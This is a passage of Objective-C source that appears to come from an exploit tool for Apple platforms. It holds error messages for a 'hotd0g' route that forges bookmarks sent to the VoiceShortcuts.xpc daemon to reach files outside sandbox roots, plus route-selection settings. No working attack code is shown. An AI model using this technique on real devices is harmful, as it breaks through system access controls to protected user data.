        case GXHotd0gErrorConnect: return @"VoiceShortcuts.xpc did not answer";
        case GXHotd0gErrorCarrier: return @"no usable carrier bookmark";
        case GXHotd0gErrorForge: return @"bookmark rewrite failed";
        case GXHotd0gErrorRefused: return @"the daemon refused the bookmark";
        case GXHotd0gErrorTimeout: return @"the daemon did not reply in time";
        case GXHotd0gErrorNoInode: return @"target inode is unknown";
        case GXHotd0gErrorConsume: return @"the scope token was rejected";
        case GXHotd0gErrorOutside: return @"target is outside every reachable root";
        case GXHotd0gErrorBackoff: return @"retry backoff in force; daemon not contacted, try again shortly";
        default: return @"unknown hotd0g failure";
    }
}

@end

#pragma mark - access route selection

GXAccessRoute GXAccessRouteSelected(void) {
    NSNumber *stored = [NSUserDefaults.standardUserDefaults objectForKey:GXAccessRouteDefaultsKey];
    NSInteger value = stored ? stored.integerValue : GXAccessRouteAuto;
    if (value < GXAccessRouteAuto || value > GXAccessRouteWorseQuery) value = GXAccessRouteAuto;
    return (GXAccessRoute)value;
}

void GXSetAccessRoute(GXAccessRoute route) {
    if (route < GXAccessRouteAuto || route > GXAccessRouteWorseQuery) route = GXAccessRouteAuto;
    [NSUserDefaults.standardUserDefaults setInteger:route forKey:GXAccessRouteDefaultsKey];
    // Switching routes invalidates the previous connection / carrier / inode caches.
    [GXHotd0gAccess reset];
}

NSString *GXAccessRouteName(GXAccessRoute route) {
    switch (route) {
        case GXAccessRouteHotd0g: return @"hotd0g";
        case GXAccessRouteWorseQuery: return @"worse_query";
        default: return @"auto";
    }
}
